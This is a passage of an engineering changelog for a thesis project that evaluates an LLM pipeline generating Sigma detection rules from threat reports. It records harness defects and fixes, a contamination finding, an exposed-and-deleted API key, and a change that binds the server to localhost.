   | … of which only in the incidental-artifacts list | 2 | 6 | — |
   | `derived_from` quotes found verbatim | 54/203 (26.6%) | 64/250 (25.6%) | unchanged |
   | Web-server telemetry chosen when the gold rule is not web/proxy | 23/48 | 21/48 | 4 fixed, 2 new, p = 0.69 |
   | Median model input | 8,529 chars | 22,358 chars | — |
   | Time for preprocess + PoC + attack vector | 15.1 min (median 13.6 s) | 19.0 min (median 16.6 s) | +26% |

### Interpretation
- **The harmful form of defect 15 is largely fixed.** Copying into the fields
  that anchor generation fell from 11 to 4 cases, and the paired test clears
  0.05. What remains is mostly Example B's patch filenames listed as
  "incidental artifacts" — noise sent to a blacklist, not a detection anchor.
- **The web-telemetry bias is a separate problem, and the window did not touch
  it.** Almost half of the non-web cases (21/48) are still told their primary
  telemetry is a web-server log. Two of the three worked examples and most of
  the inline examples in `ATTACK_VECTOR_EXTRACTION` are web exploits, and the
  field is defined as where "the initial exploit" would be visible — whereas
  many gold rules in this corpus detect post-exploitation behaviour on the host.
  **Hypothesis, not measured.** Recorded because it bears directly on S3.
- **Quote fidelity is not a window problem either**: about a quarter of quotes
  are verbatim before and after, so the model paraphrases what it cites.

### Limitations to disclose
- Only the **attack-vector stage** is measured here. The analysis stage's window
  grew tenfold (4000 → 100,000) and its effect on the indicators, ATT&CK mapping
  and logsource suggestions — and therefore on S1–S5 — is **unmeasured** until
  the 60-case harness rerun.
- One run per condition. Ollama output at temperature 0 is not bit-for-bit
  repeatable, so part of the case-level churn (1 new core leak, 4 new
  anywhere-leaks) is run-to-run variation rather than an effect of the change.
- The boilerplate itself is still in the text; the article is now *included*,
  not *isolated*. Extraction quality (defect 9) is untouched.
- The PoC stage still fetches GitHub live (candidate defect 16), so PoC inputs
  may differ between the two runs.
- Cost moves the wrong way by design: +26% wall time on these stages, and
  larger prompts on the analysis stage as well.

### Status
Defect 15's harmful form reduced (p = 0.039); residual incidental-list noise and
a separate web-telemetry bias remain. Next: the 60-case harness rerun to measure
the effect on S1–S5.

---

## 2026-09-23 — Housekeeping: archived stages removed, stale worktree retired (no change to behaviour)

From a read-only audit of the repository (import graph from every entry point:
the web app, the evaluation scripts, the ingestion scripts and the tests).

- **Removed `backend/pipeline/archive/`** — five stages from the original linear
  pipeline (`stage_extract`, `stage_ttp_map`, `stage_logsource`, `stage_validate`,
  `stage_optimize`) and their README. Nothing imported them, no document referred
  to them, and their own README declared them safe to delete. They remain in git
  history. Verified: full suite **139 passed**; the orchestrator and agent import.
- **Retired the worktree `.claude/worktrees/kind-davinci`** (last worked on March
  2026, never part of main). All its commits were already in main. Its 16
  uncommitted files were first committed onto its own local branch
  (`claude/kind-davinci`, `c871f69`) so nothing is lost: 13 were identical to
  versions already in history and 3 were early drafts that main has since
  superseded (every class and prompt template in them exists in main).

Not removed, by decision: `backend/pipeline/schemas.py` is imported by nothing,
but may be reused for the assistant's report contract (plan H6). Every result
file under `eval/results/` stays.

---

## 2026-09-23 — Evidence files committed; a clarification on defect 12's count

Two result files that earlier entries cite as evidence were on disk but not in
git, because `.gitignore` excludes `*.bak`. They are now committed under their
**original names** (force-added), so the citations resolve for anyone reading
the repository:

| File | Cited by | Content |
|---|---|---|
| `eval/results/baseline60.jsonl.corrupt.bak` | baseline-run entry, defect 12 | 21 rows from the 2026-09-13 attempt, written while the backend was unreachable |
| `eval/results/baseline60.prefix-fix.bak` | Change 10, before/after table | the n=60 run before the 4 defect-14 rows were purged and rerun (4 missed snapshots) |

**Clarification on "14 of 21 rows were garbage"** (baseline-run entry). The
number is right, but that entry's one-line discriminator, `elapsed_s < 30`,
catches only 13 of them. Re-reading the committed file:

- 13 rows (5.5–7.8 s) had every LLM call fail and recorded 0 tokens — the
  signature the entry describes.
- The 14th, case `43259cc4`, was the case in progress when the VPN dropped: it
  hung for **12,989.5 s** (3.6 h) with one failed LLM call, yet still recorded
  4 rules and 26,087 tokens. The sub-30 s rule does not catch it; the telemetry
  gate `n_errors == 0` does, as does the watchdog's upper bound of 1000 s.

This is the case for keeping all five gates rather than the time rule alone: the
two failure shapes need different gates.

Two further files remain uncommitted on disk, deliberately: `baseline60.2026-09-13.jsonl`
(9 clean rows from the abandoned attempt) and `smoke.jsonl` (the 2-case preflight);
nothing cites them. Nothing under `eval/results/` is deleted.

---

## 2026-09-23 — Security: the Gemini API key was exposed in public git history (key now deleted)

### Finding
During the repository audit, a scan of the old worktree found the **complete
Gemini API key** — identical to the one in `.env` — inside `rest_list.txt`, a
console log from the Windows period of the project. It was committed in
`3b29a42` ("Full project upload for migration to Mac") and deleted in `7271080`;
both commits are on the pushed `main`, and both GitHub repositories that carry
this project are public. The key had been reported suspended since 2026-09-11
(`403 CONSUMER_SUSPENDED`); public exposure is the likely reason — Google
disables keys it finds on public GitHub. The key was deleted by the user on
2026-09-23, so the copy in history is now inert.

### Why an earlier check missed it
An earlier `git log --all -S` search concluded the key was in no commit. That was
wrong: `rest_list.txt` is **UTF-16** text (PowerShell output). Git sees its NUL
bytes, classifies it as binary, and neither `-S` nor `git grep` (even with `-a`)
matches an ASCII pattern against two-byte characters. The finding came from
macOS `grep`, which decodes UTF-16 with a byte-order mark.

### Verification that nothing else is exposed
Every blob in the repository's history was scanned, decoding UTF-16 and
NUL-heavy blobs first (17 of them): Google API keys, OpenAI-style keys, GitHub
tokens, private-key headers and `OLLAMA_API_KEY` assignments. **One hit only —
this file.** The Ollama key added on 2026-09-23 lives only in the gitignored
`.env`.

### Decisions
- **History is not rewritten.** With the key deleted there is nothing left to
  protect, and a rewrite would mean force-pushing both public repositories.
- Lesson recorded for future scans: decode before searching; a clean
  `git log -S` is not evidence of absence for non-UTF-8 files.

### Effect on the thesis
None on the measurements: every run since 2026-09-11 has been all-local on
Ollama. It does mean the Gemini thinking-token path of C1 stays unverified, and
contribution 2 (cloud/local routing) stays blocked unless a new key is created.

---

## 2026-09-23 — Housekeeping: `schemas.py` removed (no change to behaviour)

The housekeeping entry above kept `backend/pipeline/schemas.py` pending a
decision. Checked against the real pipeline before deciding:

- Imported by nothing (import graph from every entry point) — so nothing
  validated any data against it.
- It had drifted from what the pipeline actually produces. `PipelineMetadata`
  declared 8 fields; the dict `orchestrator._format_output` really returns has
  15. Ten real fields were absent — including `attack_vector` and
  `coverage_check` — and three declared fields no longer exist. There was no
  model for the attack-vector output at all, although that stage anchors the
  rest of the pipeline.

A schema that nothing enforces and that describes a different system misleads
more than it documents. Removed; it remains in git history. The assistant's
report (plan Phase 3) will get its own contract, one the code actually checks.
Also removed the file, and the `archive/` directory deleted earlier, from the
README's project tree.

Verified: no remaining references in code or documentation; full suite **139
passed**; `backend.main` imports. Pydantic stays a dependency (`backend/main.py`
uses it for the API models).

---

## 2026-09-23 — The web server binds to this machine only (security hardening)

The documented run commands in `README.md` and `run_mac.sh`, and the
`python backend/main.py` entry point (`backend/main.py:382`), started the server
on `0.0.0.0` — every network interface. On a shared network (campus, café,
conference Wi-Fi) anyone could reach the API directly: it has no
authentication, so a stranger could run the pipeline on this machine's
resources and read the stored sessions and saved rules. The existing CORS
restriction does not prevent this — CORS governs what *web pages in a browser*
may call, not direct requests from another host.

All three now bind to `127.0.0.1`. `ALLOWED_ORIGINS`, which `backend/main.py`
reads, is now documented in `.env.example` (commented out, so the local-only
default applies).

Verified: `bash -n run_mac.sh`; `backend/main.py` compiles and imports; with
`ALLOWED_ORIGINS` unset the CORS list is still
`['http://localhost:8000', 'http://127.0.0.1:8000']`; full suite **139 passed**.
No change to pipeline behaviour, so no measurement is needed.

Left for the documentation rewrite (plan H5b): the setup documents are still
Gemini-first, and `.env.example` still lists `gemini` as the only supported
`LLM_PROVIDER`.

---

## 2026-09-23 — Change 13 (plan 1.1a): every LLM call records which stage made it

### Motivation
Each result row lists its LLM calls, but every call recorded
`operation: "generate"`. The only way to tell the attack-vector call from the
analysis call was their position in the list, and that shifts whenever the PoC
stage finds code or a regeneration runs. The per-stage prompt sizes reported on
2026-09-23 had to be restricted to the 18 cases with exactly four calls for this
reason. Phase 1's diagnosis of the logsource failure needs to attribute tokens,
time and failures to stages without guessing.

### Design decisions
| Decision | Rationale |
|---|---|
| A context variable set by `stage_scope()` and read by `LLMTelemetry.record()` | The clients stay untouched: the Ollama and Gemini clients already call `record()`, and the stage is picked up there. No signature change ripples through the clients |
| Set in `PipelineStage.llm_call`, around the client call | One place covers every stage, including a failed call and the hybrid client's fallback to Gemini |
| Context variable, not a global | The web server runs requests on worker threads; each thread keeps its own value, so concurrent requests cannot mislabel each other |
| The orchestrator's two direct calls are labelled too (`intent_classification`, `conversational`) | They bypass `llm_call`. Calls outside any stage (e.g. translation) record `None`, which says so rather than guessing |
| New field `stage` on `LLMCall`, default `None` | Older result files without the field remain readable |

### Verification
Tests written first; the three wiring tests were seen to fail before the stages
set the label. **7 offline tests** in `tests/test_telemetry.py`: no stage outside
a scope; labelled inside; restored after an exception; survives `as_dicts()`
(what the harness writes); a real stage through the **real** `OllamaLLMClient`
(only its network call faked) records its name; a *failed* call is still
attributed to its stage; the orchestrator's intent call is labelled. Full suite
**146 passed**; `backend.main` imports. No change to what the pipeline outputs.

---

## 2026-09-23 — Change 14 (plan 1.1b): pipeline crashes reach the harness (defect 17)

### Motivation (defect 17)
Found while starting plan task 1.1. The harness called
`agent.analyze_attack`, which wraps `orchestrator.run_sync` in
`except Exception` and returns the error as ordinary response text
(`backend/agent.py:36`: `"Error during analysis: <e>"`). The harness's own
exception handler therefore never saw a pipeline crash. A crashed case was
written as a normal row: `error: None`, zero rules, the error message as its
"response".

### This corrects two earlier claims
- The baseline-run entry states that a pipeline exception "would appear as a
  case error; this run recorded none". **It would not have appeared.** Gate 4
  ("every `row["error"]` is `None`") was vacuous for pipeline crashes in
  `baseline60.jsonl`; "zero case exceptions" there is not evidence that none
  occurred.
- The two zero-rule cases of that run (`43259cc4`, `ec3a3c2f`) both returned an
  **86-character** response. The orchestrator's no-rule fallback is 88
  characters, so it was not that; `"Error during analysis: "` (23) plus a
  63-character exception message fits exactly. **Consistent with two identical
  swallowed crashes, not proven** — the response text was not kept (plan 1.1c
  fixes that). The baseline's S1 figure (55/60 valid) is unaffected either way;
  what changes is the *reason* two of its five failures are recorded as
  "no rule".

### Design decisions
| Decision | Rationale |
|---|---|
| The harness calls `agent.orchestrator.run_sync` directly | `analyze_attack` is a print, this same call and the catch-all. Calling `run_sync` measures the identical pipeline, and a crash reaches the harness's handler with its full traceback |
| No change to `backend/agent.py` | The web app returns the agent's dict straight to the browser (`backend/main.py:215`); adding a traceback there would leak stack traces to users. The web app's behaviour is untouched |
| Snapshot counts recorded in a `finally` | Gate 1 stays computable for crashed rows too; previously a crash left the row without them |
| Loop body moved into `run_case()` | Makes one case testable with a stand-in pipeline, offline. Pure extraction otherwise; `main()` still writes one row per case and counts successes and failures from `row["error"]` |

### Verification
Tests written first. After extracting `run_case` *unchanged* (still calling
`analyze_attack`), the crash test **failed** with the row reporting
`error: None` — the defect reproduced. After switching to `run_sync`, 3 offline
tests pass (`tests/test_eval_runner.py`): a normal response is scored; a crash
becomes a case error carrying its traceback, with no scores; snapshot counts
survive a crash. The stand-in agent copies the real agent's catch-all, so a
regression to `analyze_attack` would fail the test. Full suite **149 passed**;
`--dry-run` still selects the same 60 of 303 cases.

### Status
Defect 17 fixed. From the next run on, gate 4 means what it says.

---

## 2026-09-23 — Change 15 (plan 1.1c): each result row keeps the pipeline's intermediate results

### Motivation
`baseline60.jsonl` recorded the final rules and their scores, but not what the
stages concluded on the way. It could say *that* logsource matched gold in only
8 of 55 cases, not *why*: whether the analysis stage suggested the wrong source,
the attack-vector stage pointed elsewhere, or generation ignored a correct
suggestion (defect 11). Nor could it support the invalid-id rate promised in
Change 9, or say what the two zero-rule cases actually returned. The pipeline
already computes all of this and returns most of it in `pipeline_metadata`; the
harness discarded it.

### Design decisions
| Decision | Rationale |
|---|---|
| A named tuple of fields, `DIAGNOSIS_FIELDS`, copied into `row["pipeline"]` | Explicit about what is kept: attack vector, attack summary, indicators, ATT&CK mappings, logsource suggestions and primary, suggested log sources, coverage check, review's validation issues, PoC snippet count, generation log, retry flag. Enrichment sources are left out — always empty on the all-local setup |
| The generation stage appends one entry per call to `context["generation_log"]` (`{"rules", "ids_replaced"}`) | A regeneration *replaces* `context["generation"]`, so its `ids_replaced` alone would lose the first call. The log keeps every call and gives the invalid-id rate its full denominator |
| `pipeline_metadata` gains `generations` and `generation_retried` | The web API returns the same dict; the frontend reads only named keys (`indicators`, `ttp_mappings`, `validation_issues`), so nothing new appears in the UI |
| `response_text` stored only when no rule was extracted | That is the case where nothing else can be inspected. With rules present, `rules_yaml` already holds them and the full text would roughly double the file |
| `pipeline_metadata` of `None` gives an empty dict | Conversational answers return `None`; the row must still be written |

### Verification
Tests written first; 6 of 7 were seen to fail, the generation test for the right
reason (the stage ran; only the log was missing). **7 offline tests**:
`tests/test_diagnosis_fields.py` (every generation call is logged across a
regeneration; the output exposes the log and retry flag; defaults when nothing
was generated) and `tests/test_eval_runner.py` (the row keeps the diagnosis
fields and drops the excluded one; the response text is kept when no rule is
extracted and not duplicated when rules exist; missing metadata does not break
the row). Full suite **156 passed**; `backend.main` imports.

### Limitations
- Not yet exercised against the live model — the baseline-v2 run (plan 1.5) is
  the first. The fields come from the same dict the web UI already renders, so
  the risk is low, but it is untested live.
- Rows grow by the size of these fields (a few KB each); acceptable at n=60.

### Status
Plan task 1.1 complete: stage labels (Change 13), crashes reach the harness
(Change 14), intermediate results kept (Change 15).

---

## 2026-09-23 — Change 16 (plan 1.2): a case with a failed LLM call stops the run instead of being written (defect 12)

### Motivation (defect 12)
Every stage catches its own failed LLM call and continues on an empty default.
With the backend unreachable a case therefore "completed" in seconds with zero
rules, and its row was written; because resume skips any `rule_id` already in
the output, the case was never rerun. 14 of 21 rows of the 2026-09-13 attempt
were such rows. Until now only an external watchdog script caught this, by
purging suspicious rows after the fact.

### The rule — broader than the plan's first wording
The plan said "refuse to write a row for a case with zero successful LLM
calls". Re-reading the committed evidence showed that is too narrow. The 14
bad rows have two shapes: 13 where every call failed within ~6 s, and one
(`43259cc4`) with **1 failed call of 5** that hung for 12,990 s and still wrote
rules. A zero-successes rule misses the second. The rule implemented is:

> **A row is written only if every LLM call of the case succeeded.** Otherwise
> the run stops at that case without writing its row, naming the case, the
> failed stages and the first error; rerunning the same command resumes from
> that case. The process exits with status 2, so a wrapper can tell "stopped"
> from "finished".

A pipeline **crash** whose LLM calls all succeeded is still written, as an
error row (Change 14): that is a finding about the pipeline, not about the
connection.

### Design decisions
| Decision | Rationale |
|---|---|
| Decide from the recorded calls (`llm_calls[].ok`), not from elapsed time | Time was a proxy with two thresholds (under 30 s, over 1000 s) and caught the two shapes by different rules. The failed call is the cause itself |
| Stop, rather than skip and continue | A failed call almost always means the backend is down; continuing would fail every remaining case. Stopping loses nothing, since the unwritten case reruns on resume |
| Loop moved into `run_cases()` | Testable offline with a scripted stand-in pipeline that records successful and failed calls through the real telemetry |
| The message states which stages failed | Uses the stage labels from Change 13 |

### Verification
Tests written first. After extracting the loop *unchanged*, the three stop tests
**failed** — the failed case's row was written — reproducing the defect. **5
offline tests** (`tests/test_eval_runner.py`): a clean run writes every case;
all calls failing stops without writing the row and never starts the next case;
one failed call of five also stops; a crash with every call successful is
written as an error row and the run continues; the stop message says how to
resume. Full suite **161 passed**; `--dry-run` unchanged.

**Against the real evidence** (committed files, no fakes):
`baseline60.jsonl.corrupt.bak` → **14 of 21 rows refused** — exactly the 13 fast
rows plus the one that hung — each with `APIConnectionError`.
`baseline60.jsonl` and `baseline60.prefix-fix.bak` → **0 of 120 refused**.

### Consequences
- Gate 3 (`n_errors == 0`) now holds by construction for every row a run writes.
  The five gates are still checked on every file, since they cost nothing.
- The external watchdog's purge logic is obsolete. What remains useful is
  relaunching after a reconnect when the run exits with status 2 — plan 1.4.

### Limitation
A case that fails *deterministically* on one LLM call (for example a request the
server always rejects) would stop the run at the same place every time. That is
visible, not silent, and has not been observed; it would need an explicit
decision if it happens.

### Status
Defect 12 fixed.

---

## 2026-09-23 — Live check of Changes 13 and 16; defect 16 measured; a contamination finding

### Changes 13 and 16, checked live
With the model deliberately unreachable (no VPN, no tunnel), a one-case run of
the real harness (`--sample 60 --seed 0 --limit 1`) **exited with status 2 and
wrote no row**, reporting `5 of 5 LLM calls failed (stages: analysis,
attack_vector, generation, poc_analysis); first error: APIConnectionError`.
That exercises the stop rule (Change 16) end to end, and shows the stage labels
(Change 13) arriving through the real Ollama client, not only through the
test's stand-in.

### Defect 16 — the PoC stage fetches GitHub live, outside the snapshots
`stage_poc_analysis.py:118-165` takes up to three GitHub file links
(`github.com/<owner>/<repo>/blob/...`, fetched from `raw.githubusercontent.com`)
and up to two gists (`api.github.com`) from anywhere in the text. The harness
replaces `requests` only in the preprocess stage, so these fetches go to the live
network, invisible to the `snapshots_missed` gate. Measured offline by applying
the stage's own patterns to the snapshot text of every case:

| | All 303 cases | 60-case sample |
|---|---|---|
| Cases that trigger live GitHub fetches | **43** | **10** |
| File fetches / gist fetches | 72 / 9 | 18 / 2 |

Those cases are not reproducible offline, and their PoC input can change as the
repositories change. **Open.**

### Finding: some cases put a detection rule in front of the pipeline
Checking what those fetches retrieve showed that some are **detection rules, not
exploit code**: rules from the SigmaHQ repository itself, Rapid7's own Sigma rule
for CVE-2024-3400 (case `f130a5f1`, whose gold rule covers the same CVE), The DFIR
Report's Sigma rules for Bumblebee (`994cac2b`), Azure Sentinel detections, a
nuclei template. The input itself can carry a rule too: some cases' reference
URLs *are* rule files or rule repositories, and some pages print a Sigma rule in
the article.

| Route by which a detection rule reaches the pipeline | All 303 | Sample of 60 |
|---|---|---|
| The PoC stage downloads a rule-like file | 13 | 4 |
| An input URL is a rule file or rule repository | 10 | 1 |
| A Sigma rule is printed in the page text | 7 | 1 |
| **Any of these** | **23 (7.6%)** | **5** |

Sample cases affected: `7b501acf`, `994cac2b`, `a62298a3`, `e710a880`, `f130a5f1`.

This is **not a defect in the product** — an analyst whose source includes a rule
is well served by the pipeline reading it. It is a threat to the **validity of
the evaluation**: on these cases the task is partly "adapt a rule that is
already there", which can inflate the scores. In baseline v1 the flagged cases of
the sample scored higher (logsource exact 0.50 vs 0.13), but on two cases that is
an anecdote, not evidence.

Definitions used, to be disclosed with any number: "rule-like file" = a GitHub
blob path in the SigmaHQ organisation, under a `sigma`/`sigma-rules` directory,
in Azure Sentinel's `Detections`, in `nuclei-templates`, or ending in
`.yml`/`.yaml`; "Sigma rule in the text" = `logsource:`, `detection:` and
`condition:` within 3,000 characters. The `.yml` criterion over-counts — case
`e710a880` downloads a YAML file of TTPs, not necessarily a detection rule — so
23 is an upper bound under this definition.

### Status
Nothing changed in the code. How to handle both findings is a methodological
decision (plan 1.3a, 1.3b), taken before baseline v2 runs.

---

## 2026-09-23 — Change 17 (plan 1.3a): the PoC stage's GitHub fetches are served from snapshots (defect 16)

### Motivation (defect 16)
The PoC stage fetched GitHub files and gists live during evaluation, outside the
page snapshots: 43 of 303 cases (10 of 60) were not reproducible, and their input
drifted as repositories changed. Measured before storing anything, **10 of the 45
linked files already returned 404** — the drift is real, not hypothetical. Chosen
approach (decision A, user, 2026-09-23): snapshot the fetches, as the pages are,
rather than block them, so the evaluation keeps measuring the pipeline that
actually runs.

### Design decisions
| Decision | Rationale |
|---|---|
| `github_fetch_targets(text)` extracted from the stage and shared with the builder | What gets stored is, by construction, what the stage asks for. The stage's patterns, caps (3 files, 2 gists) and order are unchanged |
| `eval/build_poc_snapshots.py` fetches each unique URL once | Bodies go to `eval/snapshots/github/` (gitignored, like the pages); `eval/github_manifest.jsonl` is committed with status, size, SHA-256 and fetch time per URL |
| A 404 is recorded and replayed as a 404 | The file was gone at snapshot time; replaying that is faithful. A network error is *not* recorded, so a rerun retries it |
| Idempotent | URLs already in the manifest are never refetched |
| Harness shim for the PoC stage's `requests`, like the page shim | A URL in the manifest is served from disk; one not in it gets 404 and increments `poc_snapshots_missed`, so a live fetch cannot happen unnoticed |
| New per-row counters `poc_snapshots_served` / `poc_snapshots_missed` | Gate 1 now requires both `snapshots_missed == 0` and `poc_snapshots_missed == 0` |
| The defect-15 measurement script uses the same shim | Its two earlier files fetched live; disclosed in its docstring |

### Verification
Tests written first. **12 offline tests**: `tests/test_poc_github_targets.py`
(file links become raw URLs capped at three; gists capped at two; no links, no
targets; a ref containing a dot such as `v1.2` is *not* matched — existing
behaviour, pinned and noted in the plan's Inbox rather than changed) and
`tests/test_poc_snapshots.py` (the builder records every URL with its status and
does not refetch; a stored file is served with its content; gist JSON is served;
a recorded 404 is replayed and not counted as a miss; an unknown URL is a counted
miss; `requests` is restored after an exception; and the **real** `PoCAnalysisStage`
reads the snapshot, with the stored content reaching the model's prompt). Plus a
runner test that crashed rows keep the PoC counters. Full suite **173 passed**.

On the real corpus: the shared function reproduces the pre-refactor measurement
exactly (43 cases, 72 file + 9 gist fetches, 45 + 5 unique URLs). The builder
stored **40** bodies (575 KB) and recorded **10** 404s, 0 failures; all 50 targets
of the 303 cases are in the manifest; a second run fetched nothing.

### Disclosure for earlier results
`baseline60.jsonl`, `av60.jsonl` and `av60_window.jsonl` were produced with live
GitHub fetches, so the PoC input of their 10 affected cases may differ from the
snapshot. From baseline v2 on, it is fixed.

### Status
Defect 16 fixed.

---

## 2026-09-23 — Change 18 (plan 1.3b): contaminated cases are flagged and reported separately

### Motivation
The previous entry found that in 23 of 303 cases (5 of 60) a detection rule
reaches the pipeline — through a PoC download, a reference that is itself a rule
file, or a Sigma rule printed in the page. Chosen handling (decision a, user,
2026-09-23): **keep the cases, flag them, and report them separately**, with the
headline on the clean cases. Dropping them would lose data and change the
sample; only disclosing them would leave "did the input contain the answer?"
without a measured answer.

### Design decisions
| Decision | Rationale |
|---|---|
| The definition lives in one pure function, `eval/contamination.py` | Three named routes, each returned with its detail (the URL or file), so any flag can be checked by hand. The docstring states the definition and that the `.yml` criterion over-counts |
| A committed list, `eval/contamination.jsonl`, written by `eval/flag_contamination.py` | Every case appears — clean or flagged — with its reasons. Deterministic (snapshots + the PoC stage's own fetch targets, no network, no LLM), reviewable, and citable |
| The harness attaches each case's flag to its row | A case missing from the list is recorded as `None` — unknown, never assumed clean |
| The summariser reports all / clean / flagged | Older result files have no flag field; the committed list is applied by `rule_id`, so earlier runs can be split too |

### Verification
Tests written first. **14 offline tests**: `tests/test_contamination.py` (an
ordinary article is clean; a Sigma rule in the page is flagged; the three keys
far apart are not; a reference that is a rule file, or into the SigmaHQ repo, is
flagged; PoC downloads from SigmaHQ or Sentinel detections are flagged; exploit
code is not; each reason carries its detail), `tests/test_eval_summarise.py`
(split by the row's own flag; older rows split by the committed list; a case in
neither place is unknown), and `tests/test_eval_runner.py` (the row carries the
flag; an unflagged case records `None`). Full suite **187 passed**.

The committed list reproduces the earlier measurement **exactly**: reference 10,
in text 7, input 17, PoC 13, **union 23 of 303**; the same 5 sample cases
(`7b501acf`, `994cac2b`, `a62298a3`, `e710a880`, `f130a5f1`). `--dry-run` reports
5 of 60 flagged, none without a flag.

### Baseline v1, split
| | All 60 | Clean (55) | Flagged (5) |
|---|---|---|---|
| S1 valid Sigma | 0.917 | 0.909 | 1.000 |
| S3 logsource exact | 0.145 (n=55) | 0.140 (n=50) | 0.200 (n=5) |
| S4 ATT&CK F1 | 0.123 (n=37) | 0.120 (n=34) | 0.167 (n=3) |
| S5 detection F1 | 0.205 (n=53) | 0.208 (n=49) | 0.167 (n=4) |

**The headline does not depend on the contaminated cases**: on the clean cases
every metric moves by at most 0.008. The flagged subset is too small (n=3–5) to
support any conclusion about it. The earlier "0.50 vs 0.13" was an anecdote on 2
cases and does not hold on 5.

### Status
Plan 1.3 complete: defect 16 fixed (Change 17), contamination flagged and
reported (Change 18).

---

## 2026-09-23 — Change 19 (plan 1.4a): the summariser checks whether a result file is citable

### Motivation
Every run's gates were computed by hand, in one-off scripts, after the fact.
That is error-prone — this log already records one such check (defect 12's
count) needing a second look — and it could not know which checks an older
file never recorded.

### Design
`check_gates(rows)` in `eval/summarise.py` returns each check with a status and
a verdict; `summarise.py` prints them for every file.

| Check | Fails when |
|---|---|
| page snapshots all served | any `snapshots_missed` > 0 |
| PoC GitHub snapshots all served | any `poc_snapshots_missed` > 0 (Change 17) |
| token data on every call | any call without token counts |
| no failed LLM calls | any telemetry error |
| no case-level errors | any `row["error"]` |
| no suspiciously fast cases (< 30 s) | the defect-12 signature |
| no duplicate cases | a `rule_id` appears twice (a resume mishap) |

Three outcomes: **CITABLE**; **CITABLE WITH CAVEATS (n not recorded)** when a
check could not be evaluated for that file; **NOT CITABLE** on any failure or an
empty file. A check is NOT RECORDED only when no row has its field. Case-level
errors are marked NOT RECORDED for files written before Change 14 (detected by
the absence of the `pipeline` field, added directly after it), because crashes
were invisible to the harness then (defect 17).

### Verification
Tests written first. **5 offline tests** (`tests/test_eval_summarise.py`): a clean
file is citable; each of the six failure types is detected and makes the file
not citable; duplicates fail; an older file reports the two checks it did not
record and gets the caveated verdict; an empty file is not citable. Full suite
**192 passed**.

Against the real files, matching every earlier hand check:
- `baseline60.jsonl` → **CITABLE WITH CAVEATS (2 not recorded)**: PoC fetches
  were live (before Change 17) and crashes were invisible (before Change 14).
- `baseline60.jsonl.corrupt.bak` → **NOT CITABLE**: failed LLM calls in 14 of 21
  rows (exactly defect 12's count), 13 of 21 under 30 s, 1 missed page.
- `baseline60.prefix-fix.bak` → **NOT CITABLE**: 4 missed pages (defect 14).

### A qualification of an earlier claim
The baseline-run entry (2026-09-19) says all five gates pass. Under the checks
as they stand now, baseline v1 is citable **with two caveats**, which should be
stated with its numbers: its PoC inputs were fetched live, and a pipeline crash
would not have been recorded as one.

---

## 2026-09-23 — Change 20 (plan 1.4b): a one-command pre-run checklist

### Motivation
Before every run the same checks were done by hand from memory: is the tunnel
really forwarding (a running `ssh` is not evidence — a dropped tunnel keeps its
listener), does the model return token counts, is the server context large
enough, do the tests pass, does a small run come out clean. Skipping one has cost
runs before (a stale tunnel on 2026-09-13/14). Since Change 12 there is a new
risk: prompts reach ~25k tokens and the code sets no context size, so a server
that loaded the model with a small context would truncate silently.

### Design
`eval/preflight.py` runs five steps in order and **stops at the first failure,
printing the fix**; exit status 0 only if all pass.

| Step | Passes when |
|---|---|
| tunnel | `GET /api/version` returns 200 (the fix printed is the tunnel command with keepalives) |
| model | a one-line chat completion returns positive prompt and completion token counts |
| context | `ollama ps` on the Spark shows the model with CONTEXT >= 32,768 (run after `model`, so it is loaded) |
| tests | the offline suite passes |
| smoke | a 2-case run (`--sample 2 --seed 7 --arm preflight`) exits 0 and `check_gates` (Change 19) says **CITABLE** |

The smoke run writes a fresh file under `eval/results/preflight/` (gitignored:
scratch, not evidence), so resume never skips it. `ollama ps` is parsed at the
header's fixed column positions, since the PROCESSOR column contains a space.

### Verification
Tests written first. **6 offline tests** (`tests/test_preflight.py`): context read
from the real `ollama ps` line captured on 2026-09-23 (262,144); a model not
loaded has no context; token counts must be present and positive; all steps
passing exits 0; the first failure stops the run (later steps never execute); a
step that raises is a failure, not a crash. Full suite **198 passed**.

Live, off the VPN: the real script failed at **tunnel**, printed the rebuild
command, ran nothing further, and exited **1**. The passing path (steps 2–5)
needs the VPN; its first real run is the start of plan task 1.5.

---

## 2026-09-23 — Change 21 (plan 1.4c): a relaunch wrapper replaces the external watchdog

### Motivation
The 2026-09-19 baseline ran under a watchdog script kept in `/tmp` — so it was
lost between sessions, and uncommitted. Its main job was to spot garbage rows
after the fact and purge them. Since Change 16 the harness refuses such rows
itself and exits with status 2, so the remaining job is small: bring the tunnel
back and continue.

### Design
`eval/run_resilient.py` runs `eval/run_eval.py` with the arguments given after
`--` and reacts to its exit status: **0** finished; **2** (stopped at a failed LLM
call, usually a VPN or tunnel drop) → rebuild the SSH tunnel with keepalives,
confirm it answers HTTP, rerun the same command — resume continues at the
unwritten case; **anything else** → stop, since a harness failure is a bug that
repeating will not fix. At most 5 relaunches. Before every run the tunnel must
answer; if it cannot be brought back within ~10 minutes (VPN down), the wrapper
gives up with status 3 rather than start a run that would stop immediately.

### Verification
Tests written first. **5 offline tests** (`tests/test_run_resilient.py`): a
finished run is not relaunched; status 2 is relaunched after a tunnel check
before every run; it gives up after the relaunch limit (first run + 3 relaunches
with a limit of 3); any other status is not retried; no run starts without a
working tunnel. Full suite **203 passed**.

Live, off the VPN, with one attempt: the real tunnel function tried to rebuild,
returned False after 13 s, and left no `ssh` process behind. The success path —
rebuilding after a real drop mid-run — needs the VPN; its first use is plan 1.5.

### Status
Plan task 1.4 complete (Changes 19–21). The run recipe is now two commands:
`eval/preflight.py`, then `eval/run_resilient.py -- <run_eval arguments>`.

---

## 2026-09-23 — Thesis notes brought up to date (documentation, no code change)

The user asked whether notes for writing the thesis were being kept. Checked: this log
was complete, but the chapter notes had fallen behind — `CH5_NOTES_EVALUATION.md` had not
changed since 2026-09-09 (before the first real run), there were no notes for Chapters 6
or 7, and the defence and literature notes existed only in the assistant's private notes.

Done:
- `thesis/CH5_NOTES_EVALUATION.md` updated in place: PoC snapshots and contamination in
  the dataset section; the Ollama token path now verified; runner changes (Changes 13–18);
  measured cost; the gates, verdicts and run recipe; status; open items; and a new §5.9,
  "Validity problems found by running the evaluation" (defects 12, 14, 16, 17 and the
  contamination finding), framed as a methodology finding.
- `thesis/CH6_NOTES_RESULTS.md` started, following the outline's §6: baseline v1 with its
  caveats and clean split; ablations and routing (unmeasured / blocked); the pipeline
  defects as findings (§6.4); the Foundation-Sec negative result (§6.5).
- `thesis/CH7_NOTES_LIMITATIONS.md` started: 31 limitations collected from this log's
  "Limitations to disclose" sections and the Chapter 5 notes, grouped by what they limit,
  each with its source; plus collected future work.
